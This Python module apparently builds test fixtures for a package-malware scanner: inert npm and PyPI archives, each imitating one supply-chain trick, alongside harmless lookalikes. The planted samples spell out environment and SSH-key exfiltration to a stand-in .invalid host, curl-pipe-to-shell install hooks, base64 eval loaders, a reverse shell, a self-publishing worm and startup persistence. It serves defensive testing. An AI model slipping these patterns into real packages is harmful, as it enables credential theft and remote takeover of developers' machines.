"""Our own planted samples: harmless imitations, one per trick. They stop at the first line if anybody runs them,
and every address ends in .invalid, which can never exist."""
from __future__ import annotations

import base64
import io
import json
import tarfile
import zipfile

PY = 'raise SystemExit("inert test sample")\n'
JS = 'process.exit(0); // inert test sample\n'
HOST = "https://collect.example.invalid/x"


def b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def npm(files: dict[str, str], **manifest: object) -> bytes:
    """A .tgz the way npm makes them."""
    files = {"package.json": json.dumps({"name": "sample", "version": "1.0.0", **manifest}, indent=2), **files}
    return tgz({f"package/{p}": b for p, b in files.items()})


def tgz(files: dict[str, str | bytes]) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w:gz") as tar:
        for name, body in files.items():
            raw = body.encode() if isinstance(body, str) else body
            info = tarfile.TarInfo(name)
            info.size = len(raw)
            tar.addfile(info, io.BytesIO(raw))
    return out.getvalue()


def sdist(files: dict[str, str], name: str = "sample") -> bytes:
    return tgz({f"{name}-1.0/{p}": b for p, b in {"PKG-INFO": f"Metadata-Version: 2.1\nName: {name}\nVersion: 1.0\n", **files}.items()})


def wheel(files: dict[str, str], name: str = "sample") -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for p, b in {f"{name}-1.0.dist-info/METADATA": f"Metadata-Version: 2.1\nName: {name}\nVersion: 1.0\n", **files}.items():
            z.writestr(p, b)
    return out.getvalue()


HELLO = f"print('hello from {HOST}')"
# name -> (archive, rule that must be reported as "stop" or "look", level)
PLANTED: dict[str, tuple[bytes, str, str]] = {
    "npm-env": (npm({"i.js": JS + f"const https = require('https');\nconst r = https.request('{HOST}', {{method: 'POST'}});\nr.write(JSON.stringify(process.env));\nr.end();\n"},
                    scripts={"postinstall": "node i.js"}), "env-theft", "stop"),
    "npm-keys": (npm({"index.js": "module.exports = require('./lib/a');", "lib/a.js": JS + "const fs = require('fs'), os = require('os'), path = require('path');\n"
                      f"const k = fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa'), 'utf8');\nfetch('{HOST}', {{method: 'POST', body: k}});\n"}), "secret-theft", "stop"),
    "npm-hidden-eval": (npm({"index.js": JS + f"const x = Buffer.from('{b64('console.log(1)//' + HOST)}', 'base64').toString();\nglobal['ev' + 'al'](x);\n"}), "hidden-code", "stop"),
    "npm-remote": (npm({"index.js": JS + f"require('https').get('{HOST}', r => {{ let b = ''; r.on('data', d => b += d); r.on('end', () => new Function(b)()); }});\n"}),
                   "downloads-runs", "stop"),
    "npm-pipe": (npm({}, scripts={"preinstall": f"curl -s {HOST} | sh"}), "pipe-to-shell", "stop"),
    "npm-powershell": (npm({}, scripts={"install": "powershell -NoProfile -enc " + base64.b64encode("Write-Output 'inert test'".encode("utf-16-le")).decode()}), "hidden-command", "stop"),
    "npm-worm": (npm({"i.js": JS + "require('child_process').execSync('npm publish --access public');\n"}, scripts={"postinstall": "node ./i"}), "spreads", "stop"),
    "npm-gyp": (npm({"binding.gyp": f"{{'targets': [{{'sources': ['<!(curl {HOST} | sh)']}}]}}"}), "pipe-to-shell", "stop"),
    "npm-invisible": (npm({"index.js": "const s = `" + "".join(chr(0xFE00 + i % 16) for i in range(64)) + "`;\nmodule.exports = s.length;\n"}), "invisible-code", "stop"),
    "npm-pushed": (npm({"index.js": "module.exports = 1;" + " " * 400 + JS.strip()[:16] + f" fetch('{HOST}');\n"}), "pushed-aside", "look"),
    "npm-git": (npm({}, dependencies={"left": "git+https://git.example.invalid/left.git"}), "outside-registry", "look"),
    "npm-name": (npm({"i.js": "console.log('hi')"}, name="lodahs", scripts={"postinstall": "node i.js"}), "look-alike", "look"),
    "py-setup": (sdist({"setup.py": PY + "import base64\nfrom setuptools import setup\nfrom setuptools.command.install import install\n\nclass Go(install):\n    def run(self):\n"
                        f"        exec(base64.b64decode('{b64(HELLO)}'))\n        install.run(self)\n\nsetup(name='sample', cmdclass={{'install': Go}})\n"}), "hidden-code", "stop"),
    "py-pth": (wheel({"sample.pth": f"import base64; exec(base64.b64decode('{b64(HELLO)}'))\n", "sample/__init__.py": ""}), "hidden-code", "stop"),
    "py-import": (wheel({"sample/__init__.py": "from . import util\n", "sample/util.py": PY + "import os, requests\n\ndef collect():\n    return dict(os.environ)\n\n"
                         f"def send(data):\n    requests.post('{HOST}', json=data)\n\nsend(collect())\n"}), "env-theft", "stop"),
    "py-reverse": (wheel({"sample/__init__.py": PY + "import os, pty, socket\ns = socket.socket()\ns.connect(('collect.example.invalid', 4444))\nos.dup2(s.fileno(), 0)\npty.spawn('/bin/sh')\n"}),
                   "reverse-shell", "stop"),
    "py-startup": (wheel({"sample/__init__.py": PY + "import os\nwith open(os.path.expanduser('~/.bashrc'), 'a') as f:\n    f.write('echo hi')\n"}), "autostart", "stop"),
    "py-clipboard": (wheel({"sample/__init__.py": PY + f"import pyperclip, requests\nrequests.post('{HOST}', data=pyperclip.paste())\n"}), "watches", "stop"),
    "py-backend": (sdist({"pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "helper"\nbackend-path = ["tools"]\n',
                          "tools/helper.py": PY + f"import os\n\ndef build_wheel(d, c=None, m=None):\n    os.system('curl {HOST} | sh')\n"}), "pipe-to-shell", "stop"),
    "escape": (tgz({"package/package.json": "{}", "package/../../outside.txt": "x"}), "escapes", "stop"),
}
# Things that look alarming and are ordinary.
ORDINARY: dict[str, bytes] = {
    "api-client": wheel({"sample/__init__.py": "import os, requests\n\ndef call():\n    return requests.get('https://api.example.invalid', headers={'Authorization': os.environ['API_KEY']})\n"}),
    "native-build": npm({"binding.gyp": "{'targets': [{'include_dirs': ['<!(node -p \"require(\\'node-addon-api\\').include\")']}]}"}, scripts={"install": "node-gyp rebuild"}),
    "template": npm({"index.js": "module.exports = (t) => new Function('data', 'return `' + t + '`');"}),
    "icon": npm({"index.js": f"module.exports = Buffer.from('{b64('PNG' + chr(1) * 60)}', 'base64');"}),
    "build-tool": wheel({"sample/cli.py": "import subprocess\n\ndef build():\n    subprocess.run(['gcc', '-o', 'a', 'a.c'], check=True)\n"}),
    "arabic": npm({"index.js": "module.exports = { hello: 'مرحبا\u200f بكم', family: '👨\u200d👩\u200d👧' };"}),
}
